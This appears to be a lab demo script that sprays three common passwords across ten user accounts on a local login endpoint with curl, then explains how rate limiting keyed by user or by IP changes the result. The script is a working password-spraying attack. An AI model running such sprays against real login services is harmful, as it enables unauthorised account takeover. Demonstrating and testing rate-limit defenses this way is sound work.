#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
source ../../common/lib.sh

need curl
echo "Spraying 3 common passwords across user1..user10 (one round per password)..."
time (for pw in 'Summer2024!' 'Password1' 'Welcome1'; do
  for i in $(seq 1 10); do
    code=$(curl -s -o /dev/null -w '%{http_code}' -d "username=user$i" --data-urlencode "password=$pw" http://localhost:5007/login)
    echo "user$i $pw -> $code"
  done
done)
echo
echo "Keyed by user: user9 and user10 return 200 on the first try; total about 25 seconds."
echo "Keyed by ip (./run.sh ip): takes several minutes. Press Ctrl+C once you see it slowing down."
